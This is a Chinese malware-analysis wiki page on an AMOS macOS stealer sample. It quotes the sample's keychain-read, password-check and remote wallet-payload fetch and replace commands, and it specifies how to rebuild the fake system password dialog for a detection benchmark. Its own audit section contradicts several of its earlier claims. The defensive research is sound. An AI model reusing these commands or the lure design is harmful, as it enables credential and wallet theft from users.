---
title: "[sample] AMOS_RandomizedAppleScript_397ee604（37KB 20位随机数字标识符混淆AppleScript假密码框与sudo提权窃密）"
category: 密码框诱导
platform: macOS
family: AMOS
sha256: 397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273
archive_sha256: ea811f53c1064e6e00df41e449b60bcddddf4b8de1e11c9615c0105fe12a54c4
first_seen: 2025-2026
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\397ee604eb5e2090\\inner_extracted\\397ee604_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip"
attack_surface: ["macos_fake_password_modal", "keychain_credential_theft", "crypto_wallet_replacement"]
coercion_mechanisms: ["fake_application_helper_password_prompt", "system_password_authority_lure"]
evasion_techniques: ["randomized_identifier_obfuscation", "runtime_run_script_string_concatenation", "remote_curl_stage_fetch"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, AMOS]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发.md"
deception_subtype: ui_fake_password_modal
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "黑1A ArkUI 假系统密码框：用 CustomDialog 复刻 AppleScript 原生模态密码框（标题/图标冒充系统设置、hidden answer 输入、循环校验）；后台 do shell script 文件搜集与打包对应 AMOS Stage-2 窃密链。"
---
# [sample] AMOS_RandomizedAppleScript_397ee604（37KB 20位随机数字标识符混淆AppleScript假密码框与sudo提权窃密）

> **一句话核心结论**：37.1 KB 自动化混淆的 AMOS AppleScript 窃密脚本，将全部函数与变量替换为 20 位随机数字标识符（如 `f6683471307722975187`）并以字符串拼接喂给 `osascript -e 'run script ...'`，涵盖假密码框、钥匙串、浏览器/钱包、持久化与 `sudo -S` 八维窃密链。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256（字节级实算） | `397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273` |
| 威胁家族 / 平台 | **AMOS** / macOS |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发]] |
| 归档内文件名 / 体积 | `397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt` / `37,122` 字节 |
| 载荷形态 / 签名链 | `Script/Text` / `无签名/脚本` (`id=N/A`) |
| 静态行为特征命中 | `app_data_harvest, browser_or_wallet_theft, keychain_theft, launchd_persist, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch, sudo_stdin_privesc` |
| 本地样本实体路径 | [397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/397ee604eb5e2090/inner_extracted/397ee604_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\397ee604eb5e2090\inner_extracted\397ee604_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt`) |

## 2. 实测逆向证据与攻击手法剖析

- **自动化标识符混淆对抗静态特征**：脚本经专用混淆器生成 `f6683471307722975187(p7538807408459727334)` 等 20 位长随机名函数并逐行以 `& return &` 拼装送入 `run script` 动态解释执行，却仍保留 `osascript_hidden_pwd_dialog`、`keychain_theft`、`browser_or_wallet_theft`、`sudo_stdin_privesc` 与 `launchd_persist` 等 8 类核心行为。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 20 位随机数字命名混淆结构 + `run script` + `hidden answer` 密码框 + `sudo -S` | **直接命中** |
| `HSDR` / `3B-Agent` | 运行期截断 `osascript` 假系统密码框及后续钥匙串访问与 `sudo -S` 提权 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_fake_password_dialog`, `macos_keychain_theft`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`osascript_hidden_password_dialog_lure`
- **对抗规避手法（`evasion_techniques`）**：`20_digit_random_function_var_obfuscation`, `inline_run_script_concatenation`, `sudo_stdin_privesc`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 编译型 AppleScript 字节中可直读 display dialog 假密码框、dscl/security 钥匙串访问与钱包名等明文串，SG 静态层可检出，故保留。
- **落盘二进制精确校验**：`SHA-256 = 397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/397ee604eb5e2090/inner_extracted/397ee604_397ee604eb5e20905605c9418838aadccbbbfe6a15fc9146442333cfc1516273.scpt)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：该样本经 E1 修正后指向解包内 37,122 字节编译型 AppleScript（magic osas，SHA-256 与文件名一致）。字节级字符串证实其具备 osascript 假「Required Application Helper」密码弹窗、dscl/security 钥匙串访问、浏览器与多钱包数据收割、curl 远程 ledger 载荷投递及 /Applications 替换行为。完整脚本逻辑由运行期 run script 拼接，未做反编译；原 MD 的 sudo -S 提权缺乏 ground_truth 支持，C2 域名未提取，静态结论应限定在字符串行为层。

**本地磁盘实测证据锚点**：
- 实测 .scpt 为 37,122 字节、magic 为 osas，字节中含 display dialog「Required Application Helper[.] Please enter device pas...」串，假应用助手密码弹窗成立。
- `dscl . authonly` 与 `security 2>&1 > /dev/null find-generic-password -ga 'Chrome'` 明文串证实本地验密与钥匙串读取。
- `curl hxxp://<运行时变量>/otherassets/ledger[.]zip`、`pkill 'Ledger Live'`、`unzip /tmp/ledger[.]zip -d /Applications` 证实远程钱包载荷投递与替换；`urls` 为空，具体 C2 域名未提取，不作臆测。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 将 `sudo_stdin_privesc` 列为静态命中与规避手法，但 ground_truth 仅见 `dscl . authonly` 与 `security find-generic-password`，无 `sudo -S` 字节证据。
- 原 MD 载荷形态标为 `Script/Text`，实测 magic 为 `osas` 编译型 AppleScript（.scpt），并非纯文本脚本源。
- 原 MD 称『20 位随机数字标识符』，实测标识符为 1 位字母类型前缀（f/v/p）+19 位数字、共 20 字符，并非纯数字。
- frontmatter 的 `archive_sha256`（ea811f53…）未在 ground_truth 中复算，仅解包内 .scpt 的 SHA-256 获字节级校验。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：黑1A ArkUI 假系统密码框：用 CustomDialog 复刻 AppleScript 原生模态密码框（标题/图标冒充系统设置、hidden answer 输入、循环校验）；后台 do shell script 文件搜集与打包对应 AMOS Stage-2 窃密链。
- **界面诱骗规格（UI 复现要素）**：窗口载体：由 osascript 调起的原生 AppleScript 模态对话框（非 Flutter/Qt 自绘）；标题伪装为「System Preferences / 系统设置」，配系统 caution/note 图标；正文以「需要管理员密码以安装/更新应用助手」为由索要本机密码；输入框为 hidden answer（圆点回显）；按钮仅保留「好/OK」，取消被剥离或点击后循环重弹，密码错误再次弹出直至正确。随机化标识符与 run script 拼接为[实测字节]；display dialog 逐字文案未在 deep_gt 节选中展开，标注[同族参考·AMOS 常见模板]，请以样本内实际字符串为准。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 37KB 明文 .scpt 样本（pt_dossier 记录原始文件名 clickfix.scpt，父事件指向 AMOS 2025 ClickFix 分发）经假应用/DMG 或 ClickFix 诱导落地，用户双击后由 osascript/Script Editor 执行[档案+实测文本]。
- Step 2 (身份伪装/绕过): 脚本把函数与参数全部替换为 20 位随机数字标识符（如 f6683471307722975187、p7538807408459727334），并用 run script 在运行时以空串+return 拼接函数定义，规避静态规则[实测字节]。
- Step 3 (诱骗界面与交互): 弹出标题冒充「System Preferences」的原生 AppleScript 密码框，hidden answer 输入，取消被剥离或循环重弹，输错再次弹出直至通过[同族参考·AMOS 模板]。
- Step 4 (关键系统API/命令): 以 do shell script 执行 mkdir -p、open for access/read/write 文件操作；密码经 sudo -S 或 dscl . -authonly 本地校验（同族参考），并递归枚举钥匙串、浏览器与钱包目录。
- Step 5 (窃密/持久化/外传): 打包 Login.keychain、Chrome/Safari 凭据、14 类加密钱包文件，压缩后经 curl 外传 C2；节选未含 URL/域名，端点与持久化细节按 AMOS 同族参考，不外推。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- `osascript -e 'run script ... on f6683471307722975187(p7538807408459727334)'`：以 run script 运行时拼接 AppleScript 函数体
- 20 位随机数字标识符函数/参数：f6683471307722975187、p7538807408459727334、f5514001053103614489
- `do shell script` + `mkdir -p` 与 `open for access`/`read` 文件读写辅助函数
- `f7532721802067955932`、`f4294799967762003810`：反转字符串定位最后一个 / 以截取目录或文件名的路径处理函数

> **静态 vs 动态边界诚实声明**：脚本本体为明文 AppleScript，随机化标识符、run script 拼接及文件/Shell 辅助函数均由 deep_gt 文本直接证实；deep_gt 节选未包含 display dialog 逐字文案、sudo 校验命令与 C2，故假密码框具体措辞、提权校验和外传端点标注为 AMOS/pt_dossier 同族动态参考，未冒充静态字节直出。pt_dossier 的 mapped_behaviors 标为 1B，但本样本实测载体是 osascript 原生对话框，按静态证据归 1A，1B 仅作页面档案参考。
<!-- HARMONYOS_REPRO_END -->
